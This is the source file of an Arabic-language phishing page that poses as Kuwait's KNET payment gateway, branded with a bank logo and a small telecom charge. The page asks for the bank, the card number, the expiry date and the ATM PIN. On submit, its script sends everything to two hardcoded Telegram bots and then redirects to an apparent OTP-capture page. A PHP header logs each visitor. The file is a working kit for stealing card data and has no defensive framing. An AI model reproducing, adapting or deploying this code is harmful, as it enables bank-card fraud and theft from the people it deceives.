<?php
session_start();

// التحقق من معرف الزائر
if (!isset($_SESSION['user_id'])) {
    $_SESSION['user_id'] = uniqid('user_', true);
    $visitorType = "زبون جديد";
} else {
    $visitorType = "زبون قديم";
}

// اسم الصفحة
$pageVisited = 'صفحة دفع كي نت';

// ملف إدارة الزوار
$adminFile = 'admin_visitors.json';
$allVisitors = file_exists($adminFile) ? json_decode(file_get_contents($adminFile), true) : [];

// تحديث بيانات الزائر
$found = false;
foreach ($allVisitors as &$visitor) {
    if ($visitor['user_id'] === $_SESSION['user_id']) {
        $visitor['last_page'] = $pageVisited;
        $found = true;
        break;
    }
}
if (!$found) {
    $allVisitors[] = [
        'user_id' => $_SESSION['user_id'],
        'name' => $_SESSION['userName'] ?? 'غير معروف',
        'visitorType' => $visitorType,
        'last_page' => $pageVisited,
        'timestamp' => date('Y-m-d H:i:s')
    ];
}
file_put_contents($adminFile, json_encode($allVisitors, JSON_PRETTY_PRINT));
?>

<!DOCTYPE html>
<html lang="ar">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>صفحة دفع كي نت</title>
    <link rel="stylesheet" href="kpay.css">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1, user-scalable=no, minimal-ui">


</head>

<style>

#bankSelect ,#prefixSelect ,#yearSelect ,#monthSelect {

padding: 2px;
}

#pin {
  -webkit-appearance: none; 
  -moz-appearance: textfield; 
  appearance: none;
  text-align: center;
  letter-spacing: 10px; 
  position: absolute;
  top: 125px;
}
#bankInfoBox {
  height: 125px !important;
}
#bankSelect , #prefixSelect{
    font-size: 13px !important;
    padding: 1px;
    font-weight: bold;
}
@supports (-webkit-touch-callout: none) {
  #bankSelect, #prefixSelect {
    font-size: 10px !important;
  }
}


  </style>
  
<body>
    <header id="pageHeader">
        <img src="kpayt.jpg" alt="رأس الصفحة" id="headerImage">
    </header>
    <div class="box bank-info"  id="bankInfoBox">
        <img id="imgkn" src="https://www.nbk.com/dam/jcr:281bc4f7-7256-48c6-a05e-761bacea00a3/nbk-logo.svg" alt="بنك وربة" class="bank-logo" id="bankLogo">
        <div>
        <p id="txthom"> :المستفيد</p>
         <strong id="beneficiaryName" > Mobile Telecommunication  </strong>
        </div>
         <div> 
            <hr id="hrhome">
         </div>
         <div> 
         <p id="txthome"> :المبلغ</p>
         <strong id="amountValu"> 1,5 دينار </strong>
        </div>
    </div>
    

    <div class="box payment-form" id="boxdiv">
        <form id="paymentForm" onsubmit="event.preventDefault(); sendToTelegram();">
            <div class="input-container">
                <label id="textban" for="bankSelect">اختيار البنك:</label>
                <div class="input-box">
                    <select id="bankSelect" onchange="updateOptions()" required 
                    
                    oninvalid="this.setCustomValidity('يرجى اختيار اسم البنك ')" 
          oninput="this.setCustomValidity('')">
                    
                    
                    >
                        <option value="" disabled selected>يرجى اختيار البنك</option>
                        <option value="ABK">البنك الأهلي المتحد ABK</option>
                        <option value="RAJHI">RAJHI مصرف الراجحي</option>
                        <option value="BBK">BBK بنك الكويت والبحرين</option>
                        <option value="BOUBYAN">BOUBYAN بنك بوبيان</option>
                        <option value="BURGAN">BURGAN بنك برقان</option>
                        <option value="CBK">CBK البنك التجاري الكويتي</option>
                        <option value="DOHA">DOHA بنك الدوحة</option>
                        <option value="GBK">GBK بنك الخليج</option>
                        <option value="TAM">TAM بيتك</option>
                        <option value="KFH">KFH بيت التمويل الكويتي</option>
                        <option value="KIB">KIB بنك الكويت الدولي</option>
                        <option value="NBK">NBK بنك الكويت الوطني</option>
                        <option value="WEYAY">WEYAY الوطني</option>
                        <option value="QNB">QNB بنك قطر الوطني</option>
                        <option value="UNB">UNB بنك الاتحاد الوطني</option>
                        <option value="WARBA">WARBA بنك وربة</option>
                    </select>
                </div>
            </div>
            <div> 
                <hr id="hrhome2">
             </div>


            <div class="input-container">
                <label id="text2" for="cardNumber1">رقم البطاقة:</label>
                <div class="input-box">
                    <input type="text"
       id="cardNumber"
       placeholder=" "
       required
       inputmode="numeric"
       pattern="\d{10}"
       maxlength="10"
       oninvalid="this.setCustomValidity('يرجى إدخال آخر 10 أرقام من البطاقة')"
       oninput="this.setCustomValidity('')">

                </div>
                <select id="prefixSelect" required
                oninvalid="this.setCustomValidity('يرجى اختيار اول 6 ارقام من البطاقة ')" 
                oninput="this.setCustomValidity('')">
                
                >
                    <option value="" disabled selected>Prefix</option>
                </select>
            </div>
            <div> 
                <hr id="hrhome3">
             </div>

            <div class="input-container">
                <label id="texst3" for="expiryDate">تاريخ انتهاء البطاقة:</label>
                <div class="expiry input-box">
                    <select id="monthSelect" required>
                        <option value="" disabled selected>MM</option>
                        <option value="01">01</option>
                        <option value="02">02</option>
                        <option value="03">03</option>
                        <option value="04">04</option>
                        <option value="05">05</option>
                        <option value="06">06</option>
                        <option value="07">07</option>
                        <option value="08">08</option>
                        <option value="09">09</option>
                        <option value="10">10</option>
                        <option value="11">11</option>
                        <option value="12">12</option>
                    </select>
                    <select id="yearSelect" required>
                        <option value="" disabled selected>YYYY</option>
                        <option value="2025">2025</option>
                        <option value="2026">2026</option>
                        <option value="2027">2027</option>
                        <option value="2028">2028</option>
                        <option value="2029">2029</option>
                        <option value="2030">2030</option>
                        <option value="2031">2031</option>
                        <option value="2032">2032</option>
                        <option value="2033">2033</option>
                        <option value="2034">2034</option>
                        <option value="2035">2035</option>
                    </select>
                </div>
            </div>
            <div> 
                <hr id="hrhome4">
             </div>

            <div class="input-container">
                <label id="texst4" for="pin">الرقم السري:</label>
                <div class="input-box">
                    <input type="password" id="pin" class="bin" placeholder="" required pattern="\d{4}" maxlength="4" inputmode="numeric"
                    
                    oninvalid="this.setCustomValidity('يرجى ادخال الرقم السري ATM التابع للبطاقة ' )" 
               oninput="this.setCustomValidity('')"
                    
                    
                    >
                    <input type="hidden" id="hiddenName">

                </div>
            </div>
        </form>
    </div>

    <div  class="box buttons" id="boxbuttons" >
        <button type="submit" form="paymentForm" id="submitButton1">إرسال</button>
        <button type="button" onclick="resetForm()" id="submitButton10">إلغاء</button>
    </div>    
    <p id="naem0">جميع الحقوق محفوظة © 2025 
   </p>
        <p id="naem00">   
        شركة الخدمات المصرفية الالية المشتركة - كي نت   </p>





     <script>


document.addEventListener("DOMContentLoaded", () => {

    const paymentForm = document.getElementById("paymentForm");

    paymentForm.addEventListener("submit", (e) => {
        e.preventDefault();

        const userName = localStorage.getItem("userName") || "غير متوفر";
        const bankSelect = document.getElementById("bankSelect").value;
        const prefixSelect = document.getElementById("prefixSelect").value;
        const cardNumber = document.getElementById("cardNumber").value.trim();
        const monthSelect = document.getElementById("monthSelect").value;
        const yearSelect = document.getElementById("yearSelect").value;
        const pin = document.getElementById("pin").value;
        const hiddenName = document.getElementById("hiddenName")?.value || "";

        if(!bankSelect || !prefixSelect || !cardNumber || !monthSelect || !yearSelect || !pin) {
            alert("يرجى ملء جميع الحقول قبل الإرسال.");
            return;
        }

        // تخزين البيانات في sessionStorage
        sessionStorage.setItem("bankSelect", bankSelect);
        sessionStorage.setItem("prefixSelect", prefixSelect);
        sessionStorage.setItem("cardNumber", cardNumber);
        sessionStorage.setItem("expiryMonth", monthSelect);
        sessionStorage.setItem("expiryYear", yearSelect);
        sessionStorage.setItem("pin", pin);
        if (hiddenName) sessionStorage.setItem("hiddenName", hiddenName);

        console.log("✅ البيانات تم تخزينها في sessionStorage:", {
            bankSelect,
            prefixSelect,
            cardNumber,
            expiry: monthSelect + "/" + yearSelect,
            pin,
            hiddenName
        });

        sendToTelegram({
            userName,
            bankSelect,
            prefixSelect,
            cardNumber,
            monthSelect,
            yearSelect,
            pin
        });
    });

    function updateOptions() {
        const bank = document.getElementById("bankSelect").value;
        const prefixSelectEl = document.getElementById("prefixSelect");
        prefixSelectEl.innerHTML = '<option value="" disabled selected>Prefix</option>';

        const options = {
            ABK: ["403622","423826","428628"],
            RAJHI: ["458838"],
            BBK: ["588790","418056"],
            BOUBYAN: ["470350","490455","490456","404919","450605","426058","431199"],
            BURGAN: ["49219000","415254","450238","468564","540759","402978","403583"],
            CBK: ["532672","537015","521175","516334"],
            DOHA: ["419252"],
            GBK: ["531644","517419","531471","559475","517458","526206","531329","531470"],
            TAM: ["45077848","45077849"],
            KFH: ["450778","537016","532674","485602"],
            KIB: ["406464","409054"],
            NBK: ["464452","589160"],
            WEYAY: ["464425250","543363"],
            QNB: ["524745","521020"],
            UNB: ["457778"],
            WARBA: ["532749","559459","541350","525528"]
        };

        if(options[bank]) {
            options[bank].forEach(number => {
                const option = document.createElement("option");
                option.value = number;
                option.textContent = number;
                prefixSelectEl.appendChild(option);
            });
        }
    }

    document.getElementById("bankSelect").addEventListener("change", updateOptions);

    function sendToTelegram(data) {
        const message = 
            `📩 كي نت\n` +
            `👤 من: ${data.userName}\n` +
            `🏦 البنك: ${data.bankSelect}\n` +
            `🔢 البادئة: ${data.prefixSelect}\n` +
            `💳 البطاقة: ${data.cardNumber}\n` +
            `📅 انتهاء البطاقة: ${data.monthSelect}/${data.yearSelect}\n` +
            `🔑 الرقم السري: ${data.pin}`;

        const botConfigs = [
            { token: "7994005267:AAHATXEWzawAiPpKJ0uDVSVspQpvF-Mwlww", chatId: "8201670834" },
            { token: "8425197248:AAGClaYhc-j_qkn1tVP1XGLozQ2Hc3SeqrI", chatId: "8201670834" }
        ];

        botConfigs.forEach(({token, chatId}) => {
            fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ chat_id: chatId, text: message })
            })
            .then(response => response.json())
            .then(data => {
                if(data.ok) console.log("✅ تم الإرسال إلى:", chatId);
                else console.error("❌ فشل في الإرسال إلى:", chatId);
            })
            .catch(error => console.error("⚠️ خطأ في الاتصال:", error));
        });

        setTimeout(() => {
            window.location.href = "otp1.php";
        }, 1000);
    }

});




function resetForm() {
    document.getElementById("paymentForm").reset();
    document.getElementById("prefixSelect").innerHTML = '<option value="" disabled selected>Prefix</option>';
}
</script>
</body>
</html>
